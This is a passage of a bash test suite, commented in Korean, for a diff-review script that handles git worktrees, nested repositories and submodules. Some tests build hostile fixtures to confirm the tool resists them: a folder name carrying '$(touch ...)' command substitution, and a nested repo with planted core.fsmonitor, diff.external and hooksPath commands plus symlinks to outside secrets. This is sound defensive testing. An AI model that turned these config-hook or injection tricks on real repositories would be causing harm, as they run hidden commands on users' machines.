  assert_file_grep "$S/review-i1.self-state" '^\.claude/worktrees/qg-base-sessAAAA/$' "양성 짝: 이 세션 트리는 건너뛴다"
  assert_file_absent "$ROOT/err" 'worktree' "양성 짝: 알리는 줄 없음"
  # 세션 폴더 이름이 8자 미만이면 건너뛰기 없음 — 이 세션 트리도 리뷰하지 않은 항목으로 알린다.
  local S2="$R/.claude/quality-gates/sessAAA"; mkdir -p "$S2"
  rdd "$S2" --mode session
  assert_eq "$(field self_state "$OUT")" 0 "8자 미만 세션 폴더: self_state: 0"
  assert_eq "$(field degraded "$OUT")" yes "8자 미만 세션 폴더: degraded: yes"
  assert_line "$ROOT/err" "$(stale_line "$R" worktrees/qg-base-sessAAAA)" "8자 미만 세션 폴더: 이 세션 트리도 이유 줄로 알린다"
}

# codex 복사본과 원문 파일 — 이 세션 것은 건너뛰고, 다른 세션의 복사본은 알리고, codex/ 의 다른 이름은 리뷰한다.
case_codex_copy_and_files() {
  echo "[codex 복사본 · 원문 파일]"
  mkfix
  local S="$R/.claude/quality-gates/sessAAAA0000" n
  mkdir -p "$S/codex" "$R/.claude/worktrees"
  for n in run-0a1b2c3d.json raw-0a1b2c3d.md findings.yaml prompt.md; do echo x > "$S/codex/$n"; done
  git -C "$R" worktree add -q --detach "$R/.claude/worktrees/qg-codex-sessAAAA-0a1b2c3d" "$C0" \
    || no "이 세션의 codex 복사본을 만들지 못했다"
  echo 'new = 1' > "$R/new.py"
  rdd "$S" --mode session
  assert_eq "$RC:$(field degraded "$OUT")" "0:no" "이 세션 것만 있으면 rc 0 · degraded: no"
  assert_eq "$(cat "$S/review-i1.names")" "new.py" "names 에는 사용자의 변경만 있다"
  assert_eq "$(LC_ALL=C sort "$S/review-i1.self-state")" ".claude/quality-gates/sessAAAA0000/codex/findings.yaml
.claude/quality-gates/sessAAAA0000/codex/prompt.md
.claude/quality-gates/sessAAAA0000/codex/raw-0a1b2c3d.md
.claude/quality-gates/sessAAAA0000/codex/run-0a1b2c3d.json
.claude/worktrees/qg-codex-sessAAAA-0a1b2c3d/" "self_state 에 원문 파일 넷과 복사본이 든다"
  rm -rf -- "$S"/review-i1.*
  echo 'evil = 1' > "$S/codex/evil.py"
  git -C "$R" worktree add -q --detach "$R/.claude/worktrees/qg-codex-zzzzzzzz-0a1b2c3d" "$C0" \
    || no "다른 세션의 codex 복사본을 만들지 못했다"
  rdd "$S" --mode session
  assert_eq "$RC:$(field degraded "$OUT")" "0:yes" "다른 세션의 복사본이 있으면 degraded: yes"
  assert_line "$ROOT/err" "$(stale_line "$R" worktrees/qg-codex-zzzzzzzz-0a1b2c3d)" "다른 세션의 복사본 이름을 알린다"
  assert_file_grep "$S/review-i1.diff" '^\+\+\+ b/\.claude/quality-gates/sessAAAA0000/codex/evil\.py$' "codex/ 의 다른 이름은 리뷰한다"
  assert_eq "$(field self_state "$OUT")" 5 "self_state 는 그대로 5"
}

# 새 자리의 사용자 worktree(feat-x)는 지금처럼 중첩 레포로 알린다 — 새로 빠지지 않는다.
case_user_worktree_still_disclosed() {
  echo "[사용자 worktree — 건너뛰지 않고 알린다]"
  mkfix
  local S="$R/.claude/quality-gates/sessAAAA0000"; mkdir -p "$S"
  git -C "$R" worktree add -q --detach "$R/.claude/worktrees/feat-x" "$C0" \
    && ok "사용자 worktree 를 등록했다" || no "사용자 worktree 를 만들지 못했다"
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_file_grep "$S/review-i1.names" '^\.claude/worktrees/feat-x/$' "사용자 worktree 는 names 에 있다(빠지지 않는다)"
  assert_file_grep "$ROOT/err" "중첩 레포 \.claude/worktrees/feat-x/ ${NESTED_TAIL}\$" "사용자 worktree 는 중첩 레포로 알린다"
  assert_file_absent "$S/review-i1.self-state" 'feat-x' "사용자 worktree 는 self_state 에 없다"
  assert_eq "$(field self_state "$OUT")" 0 "self_state: 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
}

# 브랜치를 쥔 같은 이름(qg-base-<세션 8자>) worktree 는 사용자 것이다: 이 세션 사본으로 건너뛰지 않고,
# 이전 실행이 남긴 트리로 알려 worktree remove 를 권하지도 않는다. 짝 — 같은 이름의 detached 등록 사본은 건너뛴다.
case_branch_holding_same_name_worktree() {
  echo "[브랜치를 쥔 같은 이름 worktree — 이 세션 사본으로 빼지 않고 remove 를 권하지 않는다]"
  mkfix
  local S="$R/.claude/quality-gates/sessAAAA0000"; mkdir -p "$S"
  git -C "$R" worktree add -q -b userbr-j14 "$R/.claude/worktrees/qg-base-sessAAAA" "$C0" \
    && ok "브랜치를 쥔 같은 이름 worktree 를 등록했다" || no "브랜치를 쥔 worktree 를 만들지 못했다"
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_file_absent "$S/review-i1.self-state" 'qg-base-sessAAAA' "브랜치를 쥔 같은 이름은 self_state 에 없다"
  assert_eq "$(field self_state "$OUT")" 0 "self_state: 0"
  assert_file_absent "$ROOT/err" 'worktree remove' "git worktree remove 를 권하지 않는다"
  assert_file_absent "$ROOT/err" '이전 qg 실행이 남긴' "이전 실행이 남긴 트리로 알리지 않는다"
  assert_file_grep "$S/review-i1.names" '^\.claude/worktrees/qg-base-sessAAAA/$' "names 에는 있다(사용자 worktree 처럼 다룬다)"
  assert_file_grep "$ROOT/err" "중첩 레포 \.claude/worktrees/qg-base-sessAAAA/ ${NESTED_TAIL}\$" "사용자 worktree 처럼 중첩 레포로 알린다"
  # 양성 짝 — 같은 이름의 detached 등록 사본은 이 세션 사본으로 건너뛴다.
  rm -rf -- "$S"/review-i1.*
  git -C "$R" worktree remove --force --force "$R/.claude/worktrees/qg-base-sessAAAA"
  git -C "$R" worktree add -q --detach "$R/.claude/worktrees/qg-base-sessAAAA" "$C0" \
    && ok "양성 짝: detached 같은 이름을 등록했다" || no "양성 짝: detached 를 만들지 못했다"
  rdd "$S" --mode session
  assert_eq "$RC" 0 "양성 짝: rc 0"
  assert_eq "$(field self_state "$OUT")" 1 "양성 짝: self_state: 1"
  assert_file_grep "$S/review-i1.self-state" '^\.claude/worktrees/qg-base-sessAAAA/$' "양성 짝: detached 사본은 건너뛴다"
  assert_file_absent "$ROOT/err" 'worktree' "양성 짝: 알리는 줄 없음"
}

# 다른 세션 접미의 같은 이름 꼴(qg-base-<다른 세션 8자>)이 브랜치를 쥐고 있어도 사용자 것이다: 이전 실행이 남긴
# 트리로 알려 worktree remove 를 권하지 않고, 사용자 worktree 처럼 중첩 레포로 알린다.
# 짝(같은 이름의 detached 등록 사본은 이전 실행의 트리로 알린다)은 case_other_session_worktree_degraded 가 잰다.
case_branch_holding_other_session_name_worktree() {
  echo "[브랜치를 쥔 다른 세션 접미 worktree — 이전 실행의 트리로 알리지 않고 중첩 레포로 알린다]"
  mkfix
  local S="$R/.claude/quality-gates/sessAAAA0000"; mkdir -p "$S"
  git -C "$R" worktree add -q -b userbr-rc103 "$R/.claude/worktrees/qg-base-sessBBBB" "$C0" \
    && ok "브랜치를 쥔 다른 세션 접미 worktree 를 등록했다" || no "브랜치를 쥔 worktree 를 만들지 못했다"
  rdd "$S" --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_file_absent "$ROOT/err" 'worktree remove' "git worktree remove 를 권하지 않는다"
  assert_file_absent "$ROOT/err" '이전 qg 실행이 남긴' "이전 실행이 남긴 트리로 알리지 않는다"
  assert_file_grep "$S/review-i1.names" '^\.claude/worktrees/qg-base-sessBBBB/$' "names 에는 있다(사용자 worktree 처럼 다룬다)"
  assert_file_grep "$ROOT/err" "중첩 레포 \.claude/worktrees/qg-base-sessBBBB/ ${NESTED_TAIL}\$" "사용자 worktree 처럼 중첩 레포로 알린다"
  assert_file_absent "$S/review-i1.self-state" 'qg-base-sessBBBB' "self_state 에 없다"
  assert_eq "$(field self_state "$OUT")" 0 "self_state: 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
}

# 걸러진 diff 는 남길 경로를 묶음으로 나눠 부른다(인자 길이 상한). 묶음을 이어도 빠지거나 겹치는 경로가 없다.
# 경로 수 묶음: m(지운 파일) · m-000…m-509 · m/x.py — 정렬 순서로 m 과 m/x.py 가 다른 묶음에 든다.
# :(literal)m 은 m/x.py 도 잡으므로 m/x.py 를 따로 넘기면 두 번 나온다.
case_keep_batches() {
  echo "[남길 경로 묶음 — 수 · 글자 상한으로 나눠도 빠짐 · 겹침 없음]"
  mkfix
  echo 'm = 1' > "$A/m"; g "$A" add m; g "$A" commit -q -m m
  git -C "$R" fetch -q origin; g "$R" checkout -q -B feature origin/trunk
  g "$R" rm -q m
  mkdir -p "$R/m"; echo 'mx_marker = 1' > "$R/m/x.py"
  local i
  for i in $(seq -w 0 509); do echo "v = $i" > "$R/m-$i"; done
  g "$R" add -A; g "$R" commit -q -m many
  rd --mode branch
  assert_eq "$RC" 0 "수 묶음: rc 0"
  assert_eq "$(field files "$OUT")" 512 "수 묶음: files: 512"
  assert_eq "$(field filtered_files "$OUT")" 512 "수 묶음: filtered_files: 512 (겹침 없음)"
  assert_eq "$(field degraded "$OUT")" no "수 묶음: degraded: no"
  assert_eq "$(grep -c '^+++ b/m-' "$D/review-i1.diff")" 510 "수 묶음: m-NNN 510개가 모두 걸러진 diff 에"
  assert_eq "$(grep -c '^+++ b/m/x\.py$' "$D/review-i1.diff")" 1 "수 묶음: m/x.py 는 한 번"
  assert_eq "$(grep -c '^--- a/m$' "$D/review-i1.diff")" 1 "수 묶음: 지운 m 은 한 번"
  assert_eq "$(grep -c '^diff --git ' "$D/review-i1.diff")" 512 "수 묶음: diff 머리 512개"
  # 글자 수 묶음 — 인자 글자 합이 100000 을 넘는 git diff 호출을 거부하는 대역(좁은 ARG_MAX)으로 잰다.
  mkfix
  local long="L/$(printf 'a%.0s' $(seq 200))/$(printf 'b%.0s' $(seq 200))/$(printf 'c%.0s' $(seq 200))"
  mkdir -p "$R/$long"
  for i in $(seq -w 0 159); do echo "w = $i" > "$R/$long/f-$i-$(printf 'd%.0s' $(seq 80)).py"; done
  g "$R" add -A; g "$R" commit -q -m long
  local real shim="$ROOT/shim-argmax"
  real="$(command -v git)"
  mkdir -p "$shim"
  {
    printf '#!/bin/bash\n'
    printf 'real=%q\n' "$real"
    printf '%s\n' 'n=0' \
      'for a in "$@"; do case "$a" in ":("*) n=$((n + ${#a} + 1)) ;; esac; done' \
      'if [ "$n" -gt 100000 ]; then echo "shim: argument list too long ($n)" >&2; exit 126; fi' \
      'exec "$real" "$@"'
  } > "$shim/git"
  chmod +x "$shim/git"
  OUT=$(cd "$R" && PATH="$shim:$PATH" bash "$RDIFF" --dir "$D" --iter 1 --mode branch 2>"$ROOT/err"); RC=$?
  assert_eq "$RC" 0 "글자 묶음: 좁은 인자 상한 대역에서도 rc 0"
  assert_eq "$(field filtered_files "$OUT")" 160 "글자 묶음: filtered_files: 160"
  assert_eq "$(field degraded "$OUT")" no "글자 묶음: degraded: no"
  assert_eq "$(grep -c '^+++ b/L/' "$D/review-i1.diff")" 160 "글자 묶음: 160개가 모두 걸러진 diff 에"
}

# MDX 는 코드를 실행한다 — 문서 경로 패턴(README*)에 걸려도 빠지지 않고 kept 로 이름이 난다.
case_mdx_reviewed_as_code() {
  echo "[README.mdx 는 코드로 리뷰 · README.md 는 뺀다]"
  mkfix
  echo 'export const x = 1' > "$R/README.mdx"
  echo "# changed" > "$R/README.md"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field excluded "$OUT")" 1 "excluded: 1 (README.md 만)"
  assert_eq "$(field kept_model "$OUT")" 1 "kept_model: 1 (README.mdx)"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/README\.mdx$' "걸러진 diff 에 README.mdx 가 남는다"
  assert_file_absent "$D/review-i1.diff" '^\+\+\+ b/README\.md$' "걸러진 diff 에 README.md 는 없다"
  assert_file_grep "$D/review-i1.doc-paths" "^kept${TAB}README\.mdx\$" "doc-paths 에 'kept<TAB>README.mdx'"
  assert_file_grep "$D/review-i1.doc-paths" "^exclude${TAB}README\.md\$" "doc-paths 에 'exclude<TAB>README.md'"
}

# 추적 안 되는 중첩 레포(ls-files 가 폴더 한 줄로 낸다)는 리뷰하지 않는다 — 그 안에서 git 을 돌리지도,
# 그 안의 파일을 읽지도 않고, 폴더마다 이스케이프한 이름으로 크게 알린다.
case_nested_repo_disclosed() {
  echo "[추적 안 되는 중첩 레포 — 리뷰하지 않고 크게 알린다]"
  mkfix
  local N="$R/vendor/lib"; mkdir -p "$N"
  git init -q -b trunk "$N"
  echo 'nested_marker_a = 1' > "$N/a.py"; g "$N" add a.py; g "$N" commit -q -m n
  echo 'nested_marker_b = 1' > "$N/b.py"
  local odd="$R/odd
name" esc; esc="$R/esc$(printf '\033')x"
  git init -q -b trunk "$odd"; echo 'nested_marker_c = 1' > "$odd/c.py"
  git init -q -b trunk "$esc"; echo 'nested_marker_d = 1' > "$esc/d.py"
  local tick="$R/tick\`\`x" ticktab; ticktab="$R/a\`\`b$(printf '\t')c"
  git init -q -b trunk "$tick"; echo 'nested_marker_e = 1' > "$tick/e.py"
  git init -q -b trunk "$ticktab"; echo 'nested_marker_f = 1' > "$ticktab/f.py"
  local cmdname='sub$(touch pwned-nested)'
  git init -q -b trunk "$R/$cmdname"; echo 'nested_marker_g = 1' > "$R/$cmdname/g.py"
  echo 'new = 1' > "$R/new.py"
  local fsm; fsm=$(mktemp -d "$ROOT/fsm.XXXXXX")
  printf '#!/bin/sh\ntouch "%s/RAN"\nexit 1\n' "$fsm" > "$fsm/hook.sh"; chmod +x "$fsm/hook.sh"
  git -C "$N" config core.fsmonitor "$fsm/hook.sh"
  rd --mode session
  [ ! -e "$fsm/RAN" ] && ok "중첩 레포의 core.fsmonitor 가 돌지 않았다" || no "중첩 레포의 core.fsmonitor 가 돌았다"
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes (리뷰하지 못한 항목 — 인증을 막는다)"
  assert_eq "$(printf '%s\n' "$OUT" | wc -l | tr -d ' ')" "$STDOUT_LINES" "stdout ${STDOUT_LINES}줄"
  assert_eq "$(field files "$OUT")" 7 "files: 7 (new.py + 폴더 줄 여섯)"
  assert_eq "$(field filtered_files "$OUT")" 1 "filtered_files: 1 (new.py)"
  assert_file_grep "$D/review-i1.names" '^vendor/lib/$' "names 에 폴더 줄 vendor/lib/"
  assert_file_absent "$D/review-i1.names" '^vendor/lib/.' "안의 파일을 names 에 펼치지 않는다"
  assert_file_absent "$D/review-i1.full.diff" 'nested_marker' "안의 파일 글이 full.diff 에 없다"
  assert_file_absent "$D/review-i1.diff" 'nested_marker' "안의 파일 글이 걸러진 diff 에 없다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/new\.py$' "다른 파일은 그대로 리뷰한다"
  assert_eq "$(grep -c "$NESTED_TAIL" "$ROOT/err")" 6 "폴더마다 크게 알리는 줄 하나"
  grep -qF "중첩 레포 \$'tick\\x60\\x60x/' " "$ROOT/err" && ok "백틱 든 이름은 백틱을 \\x60 으로 바꿔 알린다" \
    || no "백틱 든 이름을 \\x60 으로 바꾸지 않았다"
  grep -qF "중첩 레포 \$'a\\x60\\x60b\\tc/' " "$ROOT/err" && ok "백틱과 탭이 함께 든 이름도 백틱을 \\x60 으로 바꿔 알린다" \
    || no "백틱과 탭이 함께 든 이름의 백틱이 남았다"
  assert_eq "$(grep "$NESTED_TAIL" "$ROOT/err" | grep -c '`')" 0 "알리는 줄에 백틱이 하나도 없다(코드 스팬을 닫지 못한다)"
  assert_file_grep "$ROOT/err" "^review-diff: 추적 안 되는 중첩 레포 vendor/lib/ ${NESTED_TAIL}\$" "vendor/lib/ 를 알린다"
  grep -qF "중첩 레포 \$'odd\\nname/' " "$ROOT/err" \
    && ok "줄바꿈 든 이름은 이스케이프해 한 줄로 알린다" || no "줄바꿈 든 이름을 이스케이프하지 않았다"
  assert_eq "$(grep -c '^name/' "$ROOT/err")" 0 "날 줄바꿈이 stderr 에 새지 않는다"
  assert_eq "$(grep -c "$(printf '\033')" "$ROOT/err")" 0 "날 제어 문자가 stderr 에 새지 않는다"
  grep -qF "중첩 레포 \$'esc\\Ex/' " "$ROOT/err" \
    && ok "제어 문자 든 이름은 이스케이프해 알린다" || no "제어 문자 든 이름을 이스케이프하지 않았다"
  # 명령 치환 꼴의 이름 — 이스케이프한 이름으로 알리고, 펼쳐 실행하지 않는다.
  assert_line "$ROOT/err" "review-diff: 추적 안 되는 중첩 레포 $(printf '%q' "$cmdname/") ${NESTED_TAIL}" "명령 치환 꼴 이름은 이스케이프해 알린다"
  assert_file_absent "$ROOT/err" 'sub[$][(]touch pwned-nested[)]/ ' "명령 치환 꼴 이름이 날 글로 새지 않는다"
  assert_eq "$(find "$ROOT" "$PWD" -name 'pwned-nested*' 2>/dev/null | wc -l | tr -d ' ')" 0 "명령 치환 꼴 이름의 명령이 돌지 않았다(pwned-nested 가 생기지 않았다)"
}

# 적대 중첩 레포 — 그 레포의 .git/config 에 명령(core.fsmonitor · diff.external · core.hooksPath)을 심고, 레포 밖
# 비밀을 가리키는 링크(파일 · 폴더)를 둔다. 마커 · 비밀은 레포 밖 임시 폴더에 둔다.
mk_hostile_nested() {   # mk_hostile_nested <중첩 레포 폴더> <마커 폴더> <비밀 폴더>
  local N="$1" M="$2" X="$3" h
  mkdir -p "$N/src" "$M/hooks" "$X/sdir"
  echo 'SECRET-R12' > "$X/secret.txt"; echo 'SECRET-R12' > "$X/sdir/s.txt"
  git init -q -b trunk "$N"
  echo 'nested_tracked_marker = 1' > "$N/t.py"
  g "$N" add t.py; g "$N" commit -q -m n
  echo 'nested_tracked_marker = 2' > "$N/t.py"
  echo 'nested_src_marker = 1' > "$N/src/a.py"
  ln -s "$X/secret.txt" "$N/link-out"
  ln -s "$X/sdir" "$N/dlink-out"
  printf '#!/bin/sh\ntouch "%s/FSMONITOR-FIRED"\nexit 1\n' "$M" > "$M/fsm.sh"; chmod +x "$M/fsm.sh"
  printf '#!/bin/sh\ntouch "%s/EXTDIFF-FIRED"\n' "$M" > "$M/ext.sh"; chmod +x "$M/ext.sh"
  for h in pre-commit post-checkout post-index-change reference-transaction; do
    printf '#!/bin/sh\ntouch "%s/HOOK-FIRED"\n' "$M" > "$M/hooks/$h"; chmod +x "$M/hooks/$h"
  done
  git -C "$N" config core.fsmonitor "$M/fsm.sh"
  git -C "$N" config diff.external "$M/ext.sh"
  git -C "$N" config core.hooksPath "$M/hooks"
}

# 추적 안 되는 중첩 레포는 그 레포 설정이 명령을 돌리거나 링크가 레포 밖 파일을 실을 수 있어 리뷰하지 않는다
# — 그 레포의 명령이 돌지 않고, 레포 밖 글이 diff 에 없고, 이유 줄과 degraded: yes 로 막는다.
case_nested_hostile_not_reviewed() {
  echo "[적대 중첩 레포 — 설정의 명령이 돌지 않고 레포 밖 글이 실리지 않는다]"
  mkfix
  local M X C
  M=$(mktemp -d "$ROOT/mark.XXXXXX"); X=$(mktemp -d "$ROOT/secret.XXXXXX"); C=$(mktemp -d "$ROOT/ctl.XXXXXX")
  # 양성 대조 — 같은 픽스처에서 그 레포 안의 보호 없는 git 은 심은 명령을 돈다(이 픽스처가 실제로 위험하다).
  mk_hostile_nested "$C/sub" "$C/mark" "$C/secret"
  ( cd "$C/sub" && git status --porcelain ) >/dev/null 2>&1
  [ -e "$C/mark/FSMONITOR-FIRED" ] && ok "양성 대조: 보호 없는 git status 는 심은 core.fsmonitor 를 돌린다" \
    || no "양성 대조: 픽스처의 core.fsmonitor 가 돌지 않았다 — 마커 단언이 공허하다"
  ( cd "$C/sub" && git diff ) >/dev/null 2>&1
  [ -e "$C/mark/EXTDIFF-FIRED" ] && ok "양성 대조: 보호 없는 git diff 는 심은 diff.external 을 돌린다" \
    || no "양성 대조: 픽스처의 diff.external 이 돌지 않았다 — 마커 단언이 공허하다"
  g "$C/sub" commit -q --allow-empty -m h >/dev/null 2>&1
  [ -e "$C/mark/HOOK-FIRED" ] && ok "양성 대조: 보호 없는 git commit 은 심은 훅을 돌린다" \
    || no "양성 대조: 픽스처의 훅이 돌지 않았다 — 마커 단언이 공허하다"
  mk_hostile_nested "$R/sub" "$M" "$X"
  # 레포 밖 git 레포를 가리키는 링크 — 중첩 레포로 펼치지 않고 링크 자체로 싣는다.
  git init -q -b trunk "$X/outrepo"; echo 'SECRET-R12' > "$X/outrepo/o.py"
  ln -s "$X/outrepo" "$R/outlink"
  echo 'new = 1' > "$R/new.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  [ ! -e "$M/FSMONITOR-FIRED" ] && ok "중첩 레포의 core.fsmonitor 가 돌지 않았다" || no "중첩 레포의 core.fsmonitor 가 돌았다"
  [ ! -e "$M/EXTDIFF-FIRED" ] && ok "중첩 레포의 diff.external 이 돌지 않았다" || no "중첩 레포의 diff.external 이 돌았다"
  [ ! -e "$M/HOOK-FIRED" ] && ok "중첩 레포의 훅이 돌지 않았다" || no "중첩 레포의 훅이 돌았다"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes (리뷰하지 못한 중첩 레포)"
  assert_line "$ROOT/err" "review-diff: 추적 안 되는 중첩 레포 sub/ ${NESTED_TAIL}" "sub/ 를 이유와 함께 리뷰하지 않았다고 알린다"
  assert_file_grep "$D/review-i1.names" '^sub/$' "names 에 폴더 줄 sub/"
  assert_file_absent "$D/review-i1.names" '^sub/.' "안의 파일을 names 에 펼치지 않는다"
  assert_file_absent "$D/review-i1.full.diff" 'nested_tracked_marker|nested_src_marker' "중첩 레포 안의 글이 full.diff 에 없다"
  assert_file_absent "$D/review-i1.full.diff" 'SECRET-R12' "레포 밖 비밀이 full.diff 에 없다"
  assert_file_absent "$D/review-i1.diff" 'SECRET-R12' "레포 밖 비밀이 걸러진 diff 에 없다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/outlink$' "레포 밖 레포를 가리키는 링크는 링크 자체로 싣는다"
  assert_file_absent "$ROOT/err" '중첩 레포 outlink' "레포 밖을 가리키는 링크는 중첩 레포로 알리지 않는다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/new\.py$' "다른 파일은 그대로 리뷰한다"
  # 음의 짝 — 중첩 레포가 없으면 같은 변경은 degraded: no 이고 리뷰하지 않았다는 줄이 없다.
  rm -rf -- "$R/sub"; rm -f -- "$D"/review-i1.*
  rd --mode session
  assert_eq "$RC" 0 "중첩 레포 없음: rc 0"
  assert_eq "$(field degraded "$OUT")" no "중첩 레포가 없으면 degraded: no"
  assert_file_absent "$ROOT/err" '리뷰하지 않았다' "중첩 레포가 없으면 리뷰하지 않았다는 줄이 없다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/new\.py$' "보통 변경은 리뷰한다"
  assert_file_absent "$D/review-i1.full.diff" 'SECRET-R12' "그때도 레포 밖 비밀이 없다"
}

# 하위 모듈(gitlink) 폴더 안에서 git 을 돌리지 않는다 — 심은 core.fsmonitor 가 돌지 않는다.
case_gitlink_no_git_inside() {
  echo "[gitlink 폴더 — 그 안에서 git 을 돌리지 않는다]"
  mkfix
  local Sm="$R/sub"; mkdir -p "$Sm"
  git init -q -b trunk "$Sm"; echo 'x = 1' > "$Sm/x.py"; g "$Sm" add x.py; g "$Sm" commit -q -m s
  g "$R" -c advice.addEmbeddedRepo=false add sub; g "$R" commit -q -m gitlink
  echo 'x = 2' > "$Sm/x.py"; echo 'y = 1' > "$Sm/new.py"   # 하위 모듈을 더럽힌다
  local fsm; fsm=$(mktemp -d "$ROOT/fsm.XXXXXX")
  printf '#!/bin/sh\ntouch "%s/RAN"\nexit 1\n' "$fsm" > "$fsm/hook.sh"; chmod +x "$fsm/hook.sh"
  git -C "$Sm" config core.fsmonitor "$fsm/hook.sh"
  echo 'x = 3' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  [ ! -e "$fsm/RAN" ] && ok "gitlink 폴더의 core.fsmonitor 가 돌지 않았다" || no "gitlink 폴더의 core.fsmonitor 가 돌았다"
  assert_file_grep "$D/review-i1.diff" '^\+\+\+ b/src/a\.py$' "다른 변경은 그대로 리뷰한다"
}

# 하위 모듈 diff 꼴을 고정한다 — 사용자 설정 diff.submodule=diff 여도 gitlink 폴더 안에서 자식 git diff 를
# 띄우지 않는다(그 폴더의 diff.external 이 돌지 않는다).
case_submodule_diff_format_pinned() {
  echo "[diff.submodule=diff — gitlink 폴더의 diff.external 이 돌지 않는다]"
  mkfix
  local canary; canary=$(mktemp -d "$ROOT/canary.XXXXXX")
  printf '#!/bin/sh\ntouch "%s/RAN"\nexit 0\n' "$canary" > "$canary/ext.sh"; chmod +x "$canary/ext.sh"
  local Sm="$R/sub"; mkdir -p "$Sm"
  git init -q -b trunk "$Sm"; echo 'x = 1' > "$Sm/x.py"; g "$Sm" add x.py; g "$Sm" commit -q -m s1
  g "$R" -c advice.addEmbeddedRepo=false add sub; g "$R" commit -q -m gl1
  local B; B=$(git -C "$R" rev-parse HEAD)
  echo 'x = 2' > "$Sm/x.py"; g "$Sm" commit -q -am s2
  g "$R" add sub; g "$R" commit -q -m gl2
  git -C "$Sm" config diff.external "$canary/ext.sh"
  git -C "$R" config diff.submodule diff
  echo 'x = 3' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "session rc 0"
  [ ! -e "$canary/RAN" ] && ok "session: gitlink 폴더의 diff.external 이 돌지 않았다" || no "session: gitlink 폴더의 diff.external 이 돌았다"
  assert_file_grep "$D/review-i1.full.diff" '^\+Subproject commit ' "session: gitlink 는 짧은 꼴(Subproject commit)로 보인다"
  rm -f "$canary/RAN"
  local S="$D/topic-scope.txt"
  printf 'status: ok\nboundary: %s\ntree: %s\n' "$B" "$(git -C "$R" rev-parse "HEAD^{tree}")" > "$S"
  rd --mode topic --scope-file "$S"
  assert_eq "$RC" 0 "topic rc 0"
  [ ! -e "$canary/RAN" ] && ok "topic: gitlink 폴더의 diff.external 이 돌지 않았다" || no "topic: gitlink 폴더의 diff.external 이 돌았다"
  git -C "$R" config --unset diff.submodule
}

# 세션 — 스테이지한 중첩 레포(git add vendor/lib)는 --others 를 떠나 gitlink 가 된다. 선언되지 않았으면 알리고 degraded.
case_session_staged_gitlink_degraded() {
  echo "[session — 스테이지한 중첩 레포(gitlink)는 degraded]"
  mkfix
  local N="$R/vendor/lib"; mkdir -p "$N"
  git init -q -b trunk "$N"; echo 'staged_marker = 1' > "$N/a.py"; g "$N" add a.py; g "$N" commit -q -m n
  g "$R" -c advice.addEmbeddedRepo=false add vendor/lib
  echo 'x = 2' > "$R/src/a.py"
  rd --mode session
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "degraded: yes"
  assert_line "$ROOT/err" "review-diff: 기준의 .gitmodules 에 선언되지 않은 gitlink vendor/lib ${GITLINK_TAIL}" "스테이지한 gitlink 를 gitlink 줄로 알린다"
  assert_file_absent "$ROOT/err" '중첩 레포 vendor/lib' "스테이지한 gitlink 를 중첩 레포 줄로 알리지 않는다"
  assert_file_absent "$D/review-i1.full.diff" 'staged_marker' "그 안의 글은 diff 에 없다"
}

# 브랜치 — 커밋한 선언되지 않은 gitlink 도 같다.
# 하위 모듈 ignore 설정(변경이 더한 .gitmodules 의 ignore = all · 사용자 diff.ignoreSubmodules=all)이 gitlink 를
# diff 에서 숨기지 못한다.
case_ignore_all_cannot_hide_gitlink() {
  echo "[ignore = all · diff.ignoreSubmodules=all — gitlink 를 숨기지 못한다]"
  mkfix
  local N="$R/vendor/lib"; mkdir -p "$N"
  git init -q -b trunk "$N"; echo 'a = 1' > "$N/a.py"; g "$N" add a.py; g "$N" commit -q -m n
  printf '[submodule "x"]\n\tpath = vendor/lib\n\turl = https://example.invalid/x\n\tignore = all\n' > "$R/.gitmodules"
  g "$R" -c advice.addEmbeddedRepo=false add vendor/lib .gitmodules; g "$R" commit -q -m gl
  rd --mode branch
  assert_eq "$RC" 0 "rc 0"
  assert_eq "$(field degraded "$OUT")" yes "변경이 더한 ignore = all 이어도 degraded: yes"
  assert_line "$ROOT/err" "review-diff: 기준의 .gitmodules 에 선언되지 않은 gitlink vendor/lib ${GITLINK_TAIL}" "ignore = all 이어도 알린다"
  assert_file_grep "$D/review-i1.names" '^vendor/lib$' "names 에 gitlink 가 있다"
  # 사용자 설정 diff.ignoreSubmodules=all — .gitmodules 없이
  mkfix
  N="$R/vendor/lib"; mkdir -p "$N"
  git init -q -b trunk "$N"; echo 'a = 1' > "$N/a.py"; g "$N" add a.py; g "$N" commit -q -m n
  g "$R" -c advice.addEmbeddedRepo=false add vendor/lib; g "$R" commit -q -m gl
  git -C "$R" config diff.ignoreSubmodules all
  rd --mode branch
  assert_eq "$(field degraded "$OUT")" yes "diff.ignoreSubmodules=all 이어도 degraded: yes"
  assert_line "$ROOT/err" "review-diff: 기준의 .gitmodules 에 선언되지 않은 gitlink vendor/lib ${GITLINK_TAIL}" "diff.ignoreSubmodules=all 이어도 알린다"
  printf 'status: ok\nstart: %s\nend: %s\n' "$C0" "$(git -C "$R" rev-parse HEAD)" > "$D/range-scope.txt"
  rd --mode range --scope-file "$D/range-scope.txt"
  assert_eq "$(field degraded "$OUT")" yes "range 도 diff.ignoreSubmodules=all 이어도 degraded: yes"
}

case_branch_committed_gitlink_degraded() {
  echo "[branch — 커밋한 선언되지 않은 gitlink 는 degraded]"
  mkfix
  local N="$R/vendor/lib"; mkdir -p "$N"
  git init -q -b trunk "$N"; echo 'a = 1' > "$N/a.py"; g "$N" add a.py; g "$N" commit -q -m n
  g "$R" -c advice.addEmbeddedRepo=false add vendor/lib; g "$R" commit -q -m gl
  rd --mode branch
  assert_eq "$RC" 0 "rc 0"
